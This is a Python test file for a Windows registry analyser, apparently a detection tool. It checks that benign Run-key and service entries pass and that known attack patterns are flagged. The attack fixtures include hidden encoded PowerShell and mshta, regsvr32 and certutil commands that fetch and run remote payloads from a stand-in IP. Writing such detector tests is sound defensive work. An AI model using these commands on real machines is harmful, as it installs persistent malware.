"""Ordinary registry entries must NOT be flagged; known attack patterns must be. Run before shipping new weights or rules:
    python -m pytest tests -q
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import pytest  # noqa: E402

import reganalyze  # noqa: E402
import store  # noqa: E402

RUN = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
BENIGN = [
    (RUN, "SecurityHealth", r"REG_EXPAND_SZ: %windir%\system32\SecurityHealthSystray.exe"),
    (RUN, "OneDrive", r'REG_SZ: "C:\Users\Alex\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background'),
    (RUN, "Teams", r'REG_SZ: "C:\Program Files\Microsoft\Teams\current\Teams.exe" --processStart'),
    ("HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler", "ImagePath", r"REG_EXPAND_SZ: %SystemRoot%\System32\spoolsv.exe"),
    ("HKLM\\SYSTEM\\CurrentControlSet\\Services\\wuauserv", "ImagePath", r"REG_EXPAND_SZ: %systemroot%\system32\svchost.exe -k netsvcs -p"),
    ("HKLM\\SOFTWARE\\Google\\Chrome", "UpdateDefault", "REG_DWORD: 1"),
    ("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced", "Hidden", "REG_DWORD: 1"),
    ("HKLM\\SOFTWARE\\Classes\\txtfile\\shell\\open\\command", "", r"REG_EXPAND_SZ: %SystemRoot%\system32\NOTEPAD.EXE %1"),
    ("HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "Shell", "REG_SZ: explorer.exe"),
    ("HKLM\\SOFTWARE\\VideoLAN\\VLC", "InstallDir", r"REG_SZ: C:\Program Files\VideoLAN\VLC"),
]
ATTACKS = [
    (RUN, "Updater", "REG_SZ: powershell.exe -nop -w hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA" * 2),
    (RUN, "Helper", "REG_SZ: mshta.exe javascript:a=GetObject('script:http://198.51.100.7/a.sct').Exec()"),
    (RUN, "Sync", r"REG_SZ: regsvr32 /s /n /u /i:http://198.51.100.7/x.sct scrobj.dll"),
    (RUN, "Cache", r"REG_SZ: cmd /c certutil -urlcache -f http://198.51.100.7/p.exe %temp%\p.exe && %temp%\p.exe"),
    ("HKCU\\Software\\Vendor", "Blob", "REG_BINARY: [MZ program, 61440 bytes]"),
]


@pytest.fixture(autouse=True)
def _no_database(monkeypatch):
    monkeypatch.setattr(store, "add_finding", lambda *a, **k: None)


def judge(key, value, data):
    return reganalyze.judge_one(reganalyze.Item(key=key, value=value, data=data))


@pytest.mark.parametrize("key,value,data", BENIGN)
def test_ordinary_entries_are_not_flagged(key, value, data):
    r = judge(key, value, data)
    assert r["verdict"] == "ok", f"false alarm on a normal entry: {r['reasons']}"


@pytest.mark.parametrize("key,value,data", ATTACKS)
def test_known_attack_patterns_are_flagged(key, value, data):
    assert judge(key, value, data)["verdict"] != "ok"
